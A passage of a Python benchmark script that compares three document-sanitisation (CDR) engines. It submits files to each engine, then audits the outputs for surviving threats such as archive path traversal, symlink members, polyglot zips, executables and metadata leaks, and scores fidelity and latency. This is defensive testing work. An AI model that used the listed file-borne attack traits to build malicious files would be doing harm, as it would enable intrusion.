            while i + 1 < n:
                if data[i] == 0xFF and data[i + 1] not in (0x00,) and not (0xD0 <= data[i + 1] <= 0xD7):
                    break
                i += 1
    return None


def audit_image(data: bytes, fmt: str, path: Optional[Path], res: dict[str, Any], where: str = "") -> None:
    pre = f"{where}!" if where else ""
    try:
        with Image.open(io.BytesIO(data)) as im:
            im.load()
    except Exception as e:
        res["valid_structure"] = False
        res["validity_notes"].append(f"image_decode_failed:{type(e).__name__}")
    end = None
    if fmt == "jpeg":
        end = _jpeg_end(data)
    elif fmt == "png":
        k = data.find(b"IEND")
        end = k + 8 if k >= 0 else None
    if end is not None and end < len(data):
        trailing = data[end:]
        if b"PK\x03\x04" in trailing or b"PK\x05\x06" in trailing:
            res["active_threats"].append(f"{pre}polyglot_trailing_zip({len(trailing)}B)")
        elif trailing.strip(b"\x00"):
            res["residual_hygiene"].append(f"{pre}trailing_bytes_after_image_end({len(trailing)}B)")
    find_canaries(data, f"{pre}{fmt}_bytes", res)
    if HAS_EXIFTOOL and path is not None:
        r = subprocess.run(["exiftool", "-j", "-a", "-G1", str(path)], capture_output=True, text=True, timeout=30)
        if r.returncode == 0:
            try:
                tags = json.loads(r.stdout)[0]
                gps = sorted(k for k in tags if k.startswith("GPS:"))
                if gps:
                    res["metadata_leaks"].append(f"{pre}exif_gps_tags({len(gps)})")
                for k, v in tags.items():
                    if k.split(":")[-1] in ("Artist", "Make", "Model", "Creator", "Comment", "XPAuthor") and str(v).strip():
                        res["evidence"].setdefault(f"{pre}identifying_tags", []).append(k)
            except (ValueError, IndexError):
                pass


# ---------------------------------------------------------------- Archives


def audit_zip(data: bytes, res: dict[str, Any], where: str = "", depth: int = 0) -> None:
    pre = f"{where}!" if where else ""
    try:
        with zipfile.ZipFile(io.BytesIO(data)) as zf:
            names = zf.namelist()
            res["features"]["archive_members"] = res["features"].get("archive_members", 0) + len(names)
            for n in names:
                if ".." in n.split("/") or n.startswith("/") or re.match(r"^[A-Za-z]:", n):
                    res["active_threats"].append(f"{pre}zip_path_traversal:{n}")
                if n.endswith("/"):
                    continue
                grade_member(zf.read(n), f"{pre}{n}", res, depth)
    except Exception as e:
        res["valid_structure"] = False
        res["validity_notes"].append(f"zip_open_failed:{type(e).__name__}")


def audit_tar(data: bytes, res: dict[str, Any], where: str = "", depth: int = 0) -> None:
    pre = f"{where}!" if where else ""
    try:
        with tarfile.open(fileobj=io.BytesIO(data), mode="r:*") as tf:
            members = tf.getmembers()
            res["features"]["archive_members"] = res["features"].get("archive_members", 0) + len(members)
            for m in members:
                if m.issym() or m.islnk():
                    res["active_threats"].append(f"{pre}tar_link_member:{m.name}->{m.linkname}")
                if ".." in m.name.split("/") or m.name.startswith("/"):
                    res["active_threats"].append(f"{pre}tar_path_traversal:{m.name}")
                if m.isdev() or m.isfifo():
                    res["active_threats"].append(f"{pre}tar_device_member:{m.name}")
                if m.isfile():
                    f = tf.extractfile(m)
                    if f:
                        grade_member(f.read(), f"{pre}{m.name}", res, depth)
    except Exception as e:
        res["valid_structure"] = False
        res["validity_notes"].append(f"tar_open_failed:{type(e).__name__}")


def grade_member(data: bytes, where: str, res: dict[str, Any], depth: int) -> None:
    if depth > 4:
        res["residual_hygiene"].append(f"{where}:nesting_depth_limit")
        return
    fmt = sniff(data)
    if fmt == "pe":
        res["active_threats"].append(f"{where}:pe_executable")
    elif fmt == "pdf":
        audit_pdf(data, res, where)
    elif fmt == "ooxml":
        audit_ooxml(data, res, where)
    elif fmt == "rtf":
        audit_rtf(data, res, where)
    elif fmt in ("svg", "html"):
        audit_markup(data, fmt, res, where)
    elif fmt == "xml":
        audit_xml(data, res, where)
    elif fmt == "zip":
        audit_zip(data, res, where, depth + 1)
    elif fmt in ("targz", "tar"):
        audit_tar(data, res, where, depth + 1)
    elif fmt in IMAGE_FORMATS:
        audit_image(data, fmt, None, res, where)
    else:
        find_canaries(data, where, res)


# ---------------------------------------------------------------- Fidelity


def ooxml_ext(data: bytes) -> str:
    try:
        with zipfile.ZipFile(io.BytesIO(data)) as zf:
            n = zf.namelist()
    except zipfile.BadZipFile:
        return "zip"
    if any(x.startswith("word/") for x in n):
        return "docx"
    if any(x.startswith("xl/") for x in n):
        return "xlsx"
    if any(x.startswith("ppt/") for x in n):
        return "pptx"
    return "docx"


def to_pdf_for_render(path: Path, fmt: str, data: bytes, td: Path) -> Optional[Path]:
    if fmt == "pdf":
        return path
    if fmt in ("ooxml", "rtf"):
        ext = ooxml_ext(data) if fmt == "ooxml" else "rtf"
        return soffice_convert(path, td / "render.pdf", as_ext=ext)
    return None


def render_any(path: Path, fmt: str, data: bytes) -> tuple[Optional[Image.Image], Optional[str]]:
    """Returns (first-page/whole image, extracted text)."""
    with tempfile.TemporaryDirectory() as td:
        if fmt in IMAGE_FORMATS:
            try:
                with Image.open(io.BytesIO(data)) as im:
                    return im.convert("RGB").copy(), None
            except Exception:
                return None, None
        if fmt == "svg":
            return render_svg(path), None
        pdf = to_pdf_for_render(path, fmt, data, Path(td))
        if pdf is None:
            return None, None
        return render_pdf_first_page(pdf), pdftotext(pdf)


def layout_iou_pct(a: Image.Image, b: Image.Image, tol_px: int = 2) -> float:
    """Ink-mask IoU with a small dilation tolerance. Robust to anti-aliasing / re-rasterisation
    (Dangerzone pixel rebuild of an identical page scores ~92-95), but a blank page scores 0 and a
    12px layout shift scores ~22, so missing or displaced content is still penalised."""
    from PIL import ImageFilter

    ga = a.convert("L")
    gb = b.convert("L").resize(ga.size, Image.Resampling.BILINEAR)
    k = 2 * tol_px + 1
    ma = ga.point(lambda v: 255 if v < 200 else 0).filter(ImageFilter.MaxFilter(k))
    mb = gb.point(lambda v: 255 if v < 200 else 0).filter(ImageFilter.MaxFilter(k))
    inter = ImageStat.Stat(ImageChops.darker(ma, mb)).sum[0]
    union = ImageStat.Stat(ImageChops.lighter(ma, mb)).sum[0]
    return 100.0 if union == 0 else round(100.0 * inter / union, 2)


def psnr_db(a: Image.Image, b: Image.Image) -> Optional[float]:
    a = a.convert("RGB")
    b = b.convert("RGB").resize(a.size, Image.Resampling.BILINEAR)
    rms = ImageStat.Stat(ImageChops.difference(a, b)).rms
    mse = sum(r * r for r in rms) / 3.0
    if mse == 0:
        return 99.0
    return round(20 * math.log10(255.0 / math.sqrt(mse)), 2)


def words(t: Optional[str]) -> set[str]:
    return {w.lower() for w in re.findall(r"[A-Za-z]{4,}", t or "")}


# ---------------------------------------------------------------- Top-level audit


def audit_file(path: Optional[Path], ctx: Optional[dict[str, Any]] = None, top: bool = True) -> dict[str, Any]:
    if path is None or not path.exists() or path.stat().st_size == 0:
        r = new_audit()
        r["output_present"] = False
        r["valid_structure"] = False
        return r
    data = path.read_bytes()
    fmt = sniff(data)
    res = new_audit()
    res["output_format"] = fmt
    res["size"] = len(data)
    if fmt == "pdf":
        audit_pdf(data, res, path=path)
    elif fmt == "ooxml":
        audit_ooxml(data, res)
    elif fmt == "rtf":
        audit_rtf(data, res)
    elif fmt in ("svg", "html"):
        audit_markup(data, fmt, res)
    elif fmt == "xml":
        audit_xml(data, res)
    elif fmt in IMAGE_FORMATS:
        audit_image(data, fmt, path, res)
    elif fmt == "zip":
        audit_zip(data, res)
    elif fmt in ("targz", "tar"):
        audit_tar(data, res)
    elif fmt == "pe":
        res["active_threats"].append("pe_executable")
    else:
        find_canaries(data, fmt, res)

    # Independent openability check for office formats (LibreOffice must render it).
    img, text = (None, None)
    if fmt in ("pdf", "ooxml", "rtf", "svg") or fmt in IMAGE_FORMATS:
        img, text = render_any(path, fmt, data)
        if fmt in ("ooxml", "rtf") and img is None and HAS_SOFFICE:
            res["valid_structure"] = False
            res["validity_notes"].append("libreoffice_could_not_render")
    if fmt in ("html", "svg"):
        text = res["evidence"].get("markup_text")
    elif fmt == "xml":
        text = res["evidence"].get("xml_text")
    res["_render"] = img
    res["_text"] = text

    if ctx is not None:
        orig_img, orig_text, orig_feats = ctx.get("render"), ctx.get("text"), ctx.get("features", {})
        if img is not None and orig_img is not None:
            if ctx.get("orig_format") in IMAGE_FORMATS:
                res["image_psnr_db"] = psnr_db(orig_img, img)
                a = orig_img.convert("RGB")
                b = img.convert("RGB").resize(a.size, Image.Resampling.BILINEAR)
                mean = sum(ImageStat.Stat(ImageChops.difference(a, b)).mean) / 3
                res["visual_similarity_pct"] = round(100 * (1 - mean / 255), 2)
            else:
                res["visual_similarity_pct"] = layout_iou_pct(orig_img, img)
        ow = words(orig_text)
        if ow and ctx.get("text_doc_like"):
            rec = len(ow & words(text)) / len(ow)
            res["text_recall_pct"] = round(100 * rec, 1)
            res["text_searchable"] = rec >= 0.8
        for k, v in orig_feats.items():
            if k in ("pdf_pages", "archive_members"):
                continue
            if isinstance(v, int) and v > 0 and res["features"].get(k, 0) < v:
                res["benign_features_lost"].append(f"{k}:{v}->{res['features'].get(k, 0)}")
    return res


def strip_private(a: Optional[dict[str, Any]]) -> Optional[dict[str, Any]]:
    if a is None:
        return None
    out = {k: v for k, v in a.items() if not k.startswith("_")}
    ev = dict(out.get("evidence", {}))
    for k in list(ev):
        if k.endswith("markup_text") or k.endswith("xml_text"):
            ev[k] = ev[k][:200]
    out["evidence"] = ev
    return out


# =============================================================================
# Engine runners
# =============================================================================


def _post(url: str, body: bytes, headers: dict[str, str], timeout: int = 120) -> tuple[int, bytes, dict]:
    req = urllib.request.Request(url, data=body, method="POST", headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(), dict(r.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read(), dict(e.headers or {})


def gantry_protect(base: str, raw: bytes, name: str) -> tuple[int, dict, float]:
    q = urllib.parse.urlencode({"name": name, "policy": "default", "format": "json"})
    t0 = time.perf_counter()
    code, body, _ = _post(f"{base}/api/v4/cdr/protect?{q}", raw, {"Content-Type": "application/octet-stream"})
    ms = round((time.perf_counter() - t0) * 1000, 1)
    try:
        env = json.loads(body)
    except ValueError:
        env = {"raw": body[:300].decode("utf-8", "replace")}
    return code, env, ms


def run_gantry_cdr(base: str, case: dict[str, Any], out_dir: Path, ctx: dict[str, Any],
                   latency_repeats: int) -> dict[str, Any]:
    raw = case["path"].read_bytes()
    code, env, first_ms = gantry_protect(base, raw, case["filename"])
    api = env.get("api_response", {}) if isinstance(env, dict) else {}
    rep = api.get("report", {}) if isinstance(api, dict) else {}
    if code >= 400 and not rep:
        return {"status": f"http_{code}", "latency_ms": first_ms, "error": json.dumps(env)[:300], "audit": None}
    outcome = rep.get("outcome", "unknown")
    lat = [first_ms] + [gantry_protect(base, raw, case["filename"])[2] for _ in range(latency_repeats)]
    row: dict[str, Any] = {
        "status": outcome,
        "latency_ms": first_ms,
        "latency_ms_median": round(statistics.median(lat), 1),
        "latency_runs": len(lat),
        "engine": rep.get("engine"),
        "sanitized_filename": rep.get("sanitized_filename"),
        "sanitisation_items": len(rep.get("sanitisation_items", [])),
        "issue_items": [i.get("description") for i in rep.get("issue_items", [])][:6],
    }
    if outcome in ("disallowed", "unsupported"):
        row["status"] = "blocked" if outcome == "disallowed" else "unsupported"
        row["audit"] = None
        return row
    b64 = api.get("sanitized_base64")
    if not b64:
        row["status"] = f"{outcome}_no_bytes"
        row["audit"] = None
        return row
    out_bytes = base64.b64decode(b64)
    san_name = rep.get("sanitized_filename") or case["filename"]
    out_file = out_dir / f"gantry_{case['id']}__{Path(san_name).name}"
    out_file.write_bytes(out_bytes)
    row["output_file"] = str(out_file)

    # Pass-2 idempotency, submitted under the sanitized filename Gantry returned (e.g. .docm -> .docx).
    code2, env2, _ = gantry_protect(base, out_bytes, Path(san_name).name)
    api2 = env2.get("api_response", {}) if isinstance(env2, dict) else {}
    rep2 = api2.get("report", {}) if isinstance(api2, dict) else {}
    b2 = api2.get("sanitized_base64")
    row["pass2"] = {
        "submitted_as": Path(san_name).name,
        "http": code2,
        "outcome": rep2.get("outcome", f"http_{code2}"),
        "further_items": len(rep2.get("sanitisation_items", [])),
        "byte_identical": bool(b2) and base64.b64decode(b2) == out_bytes,
    }
    row["audit"] = audit_file(out_file, ctx)
    return row


def run_gantry_triage(base: str, case: dict[str, Any]) -> dict[str, Any]:
    raw = case["raw_bytes"] if case.get("raw_bytes") is not None else case["path"].read_bytes()
    boundary = "----GantryBenchBoundary987654"
    body = (
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"bin\"; filename=\"{case['filename']}\"\r\n"
        f"Content-Type: application/octet-stream\r\n\r\n"
    ).encode() + raw + f"\r\n--{boundary}--\r\n".encode()
    t0 = time.perf_counter()
    code, resp, _ = _post(f"{base}/api/v4/submit/", body, {"Content-Type": f"multipart/form-data; boundary={boundary}"})
    if code >= 400:
        return {"status": f"http_{code}", "latency_ms": round((time.perf_counter() - t0) * 1000, 1)}
    sid = json.loads(resp)["api_response"]["sid"]
    for _ in range(600):
        with urllib.request.urlopen(f"{base}/api/v4/submission/{sid}/", timeout=30) as r:
            s = json.loads(r.read())["api_response"]
        if s.get("state") in ("completed", "error"):
            return {"status": s.get("state"), "verdict": s.get("verdict"), "max_score": s.get("max_score"),
                    "latency_ms": round((time.perf_counter() - t0) * 1000, 1)}
        time.sleep(0.05)
    return {"status": "timeout", "latency_ms": round((time.perf_counter() - t0) * 1000, 1)}


MDC_BASE = "https://api.metadefender.com/v4"


def run_metadefender_cloud(case: dict[str, Any], out_dir: Path, ctx: Optional[dict[str, Any]],
                           rule: str) -> dict[str, Any]:
    raw = case["raw_bytes"] if case.get("raw_bytes") is not None else case["path"].read_bytes()
    headers = {"apikey": "agent-vault-placeholder", "Content-Type": "application/octet-stream",
               "filename": case["filename"]}
    if case["kind"] != "av_only":
        headers["rule"] = rule
    t0 = time.perf_counter()
    code, body, _ = _post(f"{MDC_BASE}/file", raw, headers, timeout=90)
    if code >= 400:
        return {"status": f"http_{code}", "latency_ms": round((time.perf_counter() - t0) * 1000, 1),
                "error": body.decode("utf-8", "replace")[:300], "audit": None}
    data_id = json.loads(body).get("data_id")
    if not data_id:
        return {"status": "no_data_id", "latency_ms": round((time.perf_counter() - t0) * 1000, 1), "audit": None}
    result: dict[str, Any] = {}
    polls = 0
    settle = 0
    for _ in range(150):
        polls += 1
        try:
            with urllib.request.urlopen(urllib.request.Request(f"{MDC_BASE}/file/{data_id}",
                                                               headers={"apikey": "agent-vault-placeholder"}),
                                        timeout=30) as r:
                result = json.loads(r.read())
        except urllib.error.HTTPError as e:
            if e.code == 429:
                time.sleep(2.0)
                continue
            raise
        scan_pct = result.get("scan_results", {}).get("progress_percentage", 0)
        proc_pct = result.get("process_info", {}).get("progress_percentage", scan_pct)
        san = result.get("sanitized", {}) or {}
        if scan_pct == 100 and proc_pct == 100:
            if san.get("file_path") or san.get("result") or case["kind"] == "av_only" or settle >= 3:
                break
            settle += 1
        time.sleep(1.0)
    latency_ms = round((time.perf_counter() - t0) * 1000, 1)
    scan = result.get("scan_results", {}) or {}
    proc = result.get("process_info", {}) or {}
    san = result.get("sanitized", {}) or {}
    row: dict[str, Any] = {
        "status": san.get("result") or proc.get("result", "unknown"),
        "process_result": proc.get("result"),
        "blocked_reason": proc.get("blocked_reason"),
        "profile": proc.get("profile"),
        "data_id": data_id,
        "latency_ms": latency_ms,
        "server_processing_ms": proc.get("processing_time"),
        "server_scan_ms": scan.get("total_time"),
        "polls": polls,
        "av_detected": f"{scan.get('total_detected_avs', 0)}/{scan.get('total_avs', 0)}",
        "sanitized_reason": san.get("reason"),
        "audit": None,
    }
    if case["kind"] != "av_only" and san.get("file_path"):
        try:
            with urllib.request.urlopen(urllib.request.Request(san["file_path"],
                                                               headers={"apikey": "agent-vault-placeholder"}),
                                        timeout=90) as r:
                out_bytes = r.read()
            out_file = out_dir / f"mdc_{case['id']}__{case['filename']}"
            out_file.write_bytes(out_bytes)
            row["output_file"] = str(out_file)
            row["audit"] = audit_file(out_file, ctx)
        except Exception as e:
            row["download_error"] = str(e)[:200]
    return row


def run_dangerzone(case: dict[str, Any], out_dir: Path, ctx: Optional[dict[str, Any]], ocr: bool) -> dict[str, Any]:
    if not DANGERZONE_CLI:
        return {"status": "not_installed", "audit": None}
    if not case.get("dangerzone_eligible"):
        return {"status": "not_attempted_format_out_of_scope", "audit": None}
    out_file = out_dir / f"dz_{case['id']}.pdf"
    out_file.unlink(missing_ok=True)
    with tempfile.TemporaryDirectory() as td:
        src = Path(td) / case["filename"]
        shutil.copy2(case["path"], src)
        cmd = [DANGERZONE_CLI]
        if ocr:
            cmd += ["--ocr-lang", "eng"]
        cmd += ["-o", str(out_file), str(src)]
        t0 = time.perf_counter()
        try:
            r = subprocess.run(cmd, capture_output=True, text=True, timeout=600)
        except subprocess.TimeoutExpired:
            return {"status": "timeout", "latency_ms": round((time.perf_counter() - t0) * 1000, 1), "audit": None}
        latency_ms = round((time.perf_counter() - t0) * 1000, 1)
    log = re.sub(r"\x1b\[[0-9;]*m", "", (r.stdout or "") + (r.stderr or ""))
    if r.returncode != 0 or not out_file.exists():
        err = next((ln.strip() for ln in log.splitlines() if "ERROR" in ln), log.strip().splitlines()[-1:] or [""])
        err = err if isinstance(err, str) else err[0]
        status = "unsupported" if "not supported" in err.lower() else "failed"
        if "password" in log.lower():
            status = "blocked_password_protected"
        return {"status": status, "latency_ms": latency_ms, "error": err[-200:], "audit": None}
    return {"status": "sanitized_pdf", "latency_ms": latency_ms, "ocr": bool(ocr),
            "output_file": str(out_file), "audit": audit_file(out_file, ctx)}


# =============================================================================
# Scoring
# =============================================================================

ENGINES = ("gantry", "metadefender_cloud", "dangerzone")


def classify_row(case_row: dict[str, Any], eng: str) -> str:
    r = case_row.get(eng)
    if not r:
        return "not_run"
    st = str(r.get("status", ""))
    a = r.get("audit")
    if a and a.get("output_present"):
        return "output"
    if st.startswith("not_attempted") or st == "not_installed":
        return "not_attempted"
    if eng == "gantry" and st == "blocked":
        return "blocked"
    if eng == "metadefender_cloud" and (st.lower() == "blocked" or r.get("process_result") == "Blocked"):
        return "blocked"
    if eng == "dangerzone" and st == "blocked_password_protected":
        return "blocked"
    if "unsupported" in st.lower() or (r.get("sanitized_reason") or "").lower().startswith("unsupported"):
        return "unsupported"
    return "no_output_or_error"


def summarize(rows: list[dict[str, Any]]) -> dict[str, Any]:
    out: dict[str, Any] = {}
    for eng in ENGINES:
        s: dict[str, Any] = {
            "cases_attempted": 0, "usable_outputs": 0, "blocked": 0, "unsupported": 0, "no_output_or_error": 0,
            "threat_cases": 0, "threat_neutralised_with_output": 0, "threat_neutralised_by_block": 0,
            "threat_survived_in_output": 0, "threat_case_unsupported_or_failed_no_output": 0,
            "cases_with_active_threats_surviving": [], "cases_with_residual_hygiene": [],
            "cases_with_metadata_leaks": [], "cases_with_benign_feature_loss": [],
            "invalid_outputs": [],
            "visual_similarity_mean_pct": None, "image_psnr_mean_db": None, "text_recall_mean_pct": None,
            "latency_median_ms": None, "mdc_server_multiscan_median_ms": None,
        }
        vis, psnr, rec, lat, srv = [], [], [], [], []
        for row in rows:
            if row["kind"] == "av_only":
                continue
            c = classify_row(row, eng)
            if c in ("not_run", "not_attempted"):
                continue
            s["cases_attempted"] += 1
            r = row[eng]
            if r.get("latency_ms") is not None:
                lat.append(r.get("latency_ms_median", r["latency_ms"]))
            if r.get("server_scan_ms") is not None:
                srv.append(r["server_scan_ms"])
            threat_case = bool(row["baseline"]["active_threats"])
            s["threat_cases"] += threat_case
            if c == "output":
                a = r["audit"]
                if a["valid_structure"]:
                    s["usable_outputs"] += 1
                else:
                    s["invalid_outputs"].append(row["id"])
                if a["active_threats"]:
                    s["cases_with_active_threats_surviving"].append(row["id"])
                elif threat_case:
                    s["threat_neutralised_with_output"] += 1
                if threat_case and a["active_threats"]:
                    s["threat_survived_in_output"] += 1
                if a["residual_hygiene"]:
                    s["cases_with_residual_hygiene"].append(row["id"])
                if a["metadata_leaks"]:
                    s["cases_with_metadata_leaks"].append(row["id"])
                if a["benign_features_lost"]:
                    s["cases_with_benign_feature_loss"].append(row["id"])
                if a.get("visual_similarity_pct") is not None and a.get("image_psnr_db") is None:
                    vis.append(a["visual_similarity_pct"])
                if a.get("image_psnr_db") is not None:
                    psnr.append(a["image_psnr_db"])
                if a.get("text_recall_pct") is not None:
                    rec.append(a["text_recall_pct"])
            else:
                s[c] += 1
                if threat_case:
                    if c == "blocked":
                        s["threat_neutralised_by_block"] += 1
                    else:
                        s["threat_case_unsupported_or_failed_no_output"] += 1
        s["visual_similarity_mean_pct"] = round(statistics.mean(vis), 2) if vis else None
        s["image_psnr_mean_db"] = round(statistics.mean(psnr), 2) if psnr else None
        s["text_recall_mean_pct"] = round(statistics.mean(rec), 1) if rec else None
        s["latency_median_ms"] = round(statistics.median(lat), 1) if lat else None
        s["mdc_server_multiscan_median_ms"] = round(statistics.median(srv), 1) if srv else None
        out[eng] = s

    # Pairwise fidelity on the SAME cases only (apples-to-apples).
    pairs = {}
    for a_eng, b_eng in (("gantry", "metadefender_cloud"), ("gantry", "dangerzone"), ("metadefender_cloud", "dangerzone")):
        va, vb, ra, rb, ids = [], [], [], [], []
        for row in rows:
            aa = (row.get(a_eng) or {}).get("audit")
            bb = (row.get(b_eng) or {}).get("audit")
            if not (aa and bb and aa.get("output_present") and bb.get("output_present")):
                continue
            if aa.get("visual_similarity_pct") is not None and bb.get("visual_similarity_pct") is not None:
                va.append(aa["visual_similarity_pct"])
                vb.append(bb["visual_similarity_pct"])
                ids.append(row["id"])
            if aa.get("text_recall_pct") is not None and bb.get("text_recall_pct") is not None:
                ra.append(aa["text_recall_pct"])
                rb.append(bb["text_recall_pct"])
        pairs[f"{a_eng}_vs_{b_eng}"] = {
            "common_visual_cases": ids,
            f"{a_eng}_visual_mean": round(statistics.mean(va), 2) if va else None,
            f"{b_eng}_visual_mean": round(statistics.mean(vb), 2) if vb else None,
            "common_text_cases": len(ra),
            f"{a_eng}_text_recall_mean": round(statistics.mean(ra), 1) if ra else None,
            f"{b_eng}_text_recall_mean": round(statistics.mean(rb), 1) if rb else None,
        }
    out["pairwise_common_set_fidelity"] = pairs
    return out


LATENCY_CAVEATS = [
    "Gantry latency = wall time of ONE local loopback HTTP request (format=json, includes base64 of the output) "
    "to a single-node release build on the same machine; median over repeats reported. No network RTT, no AV.",
    "MetaDefender Cloud latency = upload over the public Internet via the Agent Vault TLS-intercepting proxy + "
    "queueing + 20+ engine multiscan + Deep CDR + result polling at 1 s granularity (adds up to ~1 s) - it is NOT "
    "a CDR-engine speed measurement. MDC exposes only scan_results.total_time (multiscan engine time, "
    "reported as mdc_server_multiscan_median_ms); the Deep CDR step has no public timing field.",
    "Dangerzone latency includes starting and stopping its Podman/gVisor VM per invocation (~10 s fixed), full "
    "rasterisation and (for text documents) Tesseract OCR. A long-lived batch would amortise the VM start.",
    "Conclusion: latency columns are reported for completeness and are not comparable across engines.",
]

BIAS_NOTES = [
    "MetaDefender Cloud is graded with its public-cloud default sanitize workflow; metadata removal and many "
    "Deep CDR options are policy-configurable on MetaDefender Core but not selectable on the cloud API, so its "
    "metadata leaks reflect the cloud default, not the product's ceiling.",
    "Dangerzone is a pixel-reconstruction tool: it always converts to PDF by design, so 'format preserved' and "
    "editable-feature loss are expected trade-offs, not bugs; OCR is enabled for text documents to give it its "
    "best searchable configuration.",
    "Blocking a file is safe but yields no usable document; blocks are counted separately from sanitised outputs.",
    "Office/RTF visual similarity is measured against the HOST LibreOffice rendering. Dangerzone renders Office "
    "inputs with the LibreOffice + fonts inside its own container (DejaVu Serif substitution), so its Office-input "
    "layout IoU (~54) mostly reflects font substitution, not lost content; use text_recall for those cases. "
    "PDF-input cases (same reference renderer for all) are the fair visual comparison.",
    "Summary means (visual/text/PSNR) are over each engine's OWN usable outputs, so case sets differ; the "
    "pairwise_common_set_fidelity block compares engines only on cases where both produced output.",
    "Threat severity is not weighted: a click-required SVG javascript: link and a zero-click PDF /OpenAction "
    "both count as one surviving active threat. Empty containers (e.g. /AA << >>, <script></script>, "
    "Target=\"#\") are residual hygiene, never active.",
]


def markdown(rows: list[dict[str, Any]], summary: dict[str, Any]) -> str:
    def cell(r: Optional[dict[str, Any]], eng: str, row: dict[str, Any]) -> str:
        if not r:
            return "-"
        c = classify_row(row, eng)
        if c != "output":
            return f"{c} ({r.get('status')})"
        a = r["audit"]
        bits = [f"A{len(a['active_threats'])}", f"R{len(a['residual_hygiene'])}", f"L{len(a['metadata_leaks'])}"]
        if a["benign_features_lost"]:
            bits.append(f"F-{len(a['benign_features_lost'])}")
        if a.get("visual_similarity_pct") is not None:
            bits.append(f"vis {a['visual_similarity_pct']}")
        if a.get("image_psnr_db") is not None:
            bits.append(f"psnr {a['image_psnr_db']}")
        if a.get("text_recall_pct") is not None:
            bits.append(f"txt {a['text_recall_pct']}%")
        if not a["valid_structure"]:
            bits.append("INVALID")
        return " ".join(bits)

    lines = ["# Unbiased CDR benchmark scorecard", "",
             "Legend: A=active threats surviving, R=residual hygiene items, L=metadata leaks, F-=benign features lost, "
             "vis=layout IoU % (document ink masks, 2px tolerance) or pixel similarity % for images, psnr=image PSNR dB, txt=text recall %.", "",
             "| case | baseline A | Gantry | MetaDefender Cloud | Dangerzone |", "|---|---|---|---|---|"]
    for row in rows:
        if row["kind"] == "av_only":
            g = row.get("gantry", {})
            m = row.get("metadefender_cloud", {}) or {}
            lines.append(f"| {row['id']} | AV | verdict={g.get('verdict')} score={g.get('max_score')} | "
                         f"{m.get('status')} {m.get('av_detected')} | n/a |")
            continue
        lines.append(f"| {row['id']} | {len(row['baseline']['active_threats'])} | "
                     + " | ".join(cell(row.get(e), e, row) for e in ENGINES) + " |")
    lines += ["", "## Engine summary", "", "| metric | " + " | ".join(ENGINES) + " |", "|---|---|---|---|"]
    keys = ["cases_attempted", "usable_outputs", "blocked", "unsupported", "no_output_or_error", "threat_cases",
            "threat_neutralised_with_output", "threat_neutralised_by_block", "threat_survived_in_output",
            "threat_case_unsupported_or_failed_no_output",
            "cases_with_active_threats_surviving", "cases_with_residual_hygiene", "cases_with_metadata_leaks",
            "cases_with_benign_feature_loss", "invalid_outputs", "visual_similarity_mean_pct", "image_psnr_mean_db",
            "text_recall_mean_pct", "latency_median_ms", "mdc_server_multiscan_median_ms"]
    for k in keys:
        vals = []
        for e in ENGINES:
            v = summary[e][k]
            vals.append(f"{len(v)}: {', '.join(v)}" if isinstance(v, list) else str(v))
        lines.append(f"| {k} | " + " | ".join(vals) + " |")
    lines += ["", "## Latency caveats", ""] + [f"- {c}" for c in LATENCY_CAVEATS]
    lines += ["", "## Fairness notes", ""] + [f"- {c}" for c in BIAS_NOTES]
    return "\n".join(lines) + "\n"


# =============================================================================
# Main
# =============================================================================


def main() -> int:
    ap = argparse.ArgumentParser(description="Unbiased Gantry vs MetaDefender Cloud vs Dangerzone CDR benchmark")
    ap.add_argument("--gantry-url", required=True)
    ap.add_argument("--out-json", type=Path, required=True)
    ap.add_argument("--work-dir", type=Path, default=None, help="Corpus/output dir (default: <out-json dir>/bench_artifacts_unbiased)")
    ap.add_argument("--asset-dir", type=Path, default=None, help="Where the pinned vbaProject.bin sample lives/downloads")
    ap.add_argument("--only", default="", help="Comma-separated case ids")
    ap.add_argument("--skip-gantry", action="store_true")
    ap.add_argument("--skip-metadefender", action="store_true")
    ap.add_argument("--skip-dangerzone", action="store_true")
    ap.add_argument("--dz-no-ocr", action="store_true")
    ap.add_argument("--mdc-rule", default="multiscan,sanitize,unarchive")
    ap.add_argument("--gantry-latency-repeats", type=int, default=4)
    ap.add_argument("--reuse-metadefender-from", type=Path, default=None,
                    help="Reuse prior MDC rows ONLY when the input sha256 matches exactly")
    args = ap.parse_args()

    work = args.work_dir or (args.out_json.parent / "bench_artifacts_unbiased")
    corpus_dir, outputs_dir = work / "corpus", work / "outputs"
    if outputs_dir.exists():
        shutil.rmtree(outputs_dir)
    outputs_dir.mkdir(parents=True)
    asset_dir = args.asset_dir or (args.out_json.parent / "bench_assets")

    prior: dict[str, Any] = {}
    if args.reuse_metadefender_from and args.reuse_metadefender_from.exists():
        for c in json.loads(args.reuse_metadefender_from.read_text()).get("cases", []):
            if c.get("sha256") and "metadefender_cloud" in c:
                prior[c["sha256"]] = c["metadefender_cloud"]

    print(f"[env] qpdf={HAS_QPDF} poppler={HAS_PDFTOTEXT and HAS_PDFTOPPM} exiftool={HAS_EXIFTOOL} "
          f"oletools={HAS_OLETOOLS} soffice={HAS_SOFFICE} rsvg={HAS_RSVG} dangerzone={bool(DANGERZONE_CLI)}", flush=True)
    cases = build_corpus(corpus_dir, asset_dir)
    only = {s.strip() for s in args.only.split(",") if s.strip()}
    rows: list[dict[str, Any]] = []

    for c in cases:
        if only and c["id"] not in only:
            continue
        print(f"\n=== [{c['id']}] {c['filename']} - {c['description']}", flush=True)
        row: dict[str, Any] = {k: c[k] for k in ("id", "filename", "kind", "description", "sha256")}
        if c["kind"] == "av_only":
            row["baseline"] = {"active_threats": ["eicar"]}
            if not args.skip_gantry:
                row["gantry"] = run_gantry_triage(args.gantry_url, c)
            if not args.skip_metadefender:
                row["metadefender_cloud"] = run_metadefender_cloud(c, outputs_dir, None, args.mdc_rule)
            for e in ENGINES:
                if e in row:
                    print(f"  {e}: {json.dumps(row[e])[:240]}", flush=True)
            rows.append(row)
            continue

        base = audit_file(c["path"])
        ctx = {
            "render": base.pop("_render"),
            "text": base.pop("_text"),
            "features": base["features"],
            "orig_format": base["output_format"],
            "text_doc_like": base["output_format"] in ("pdf", "ooxml", "rtf", "html", "svg", "xml"),
        }
        row["baseline"] = strip_private(base)
        print(f"  baseline: active={base['active_threats']} leaks={len(base['metadata_leaks'])} "
              f"features={base['features']}", flush=True)

        if not args.skip_gantry:
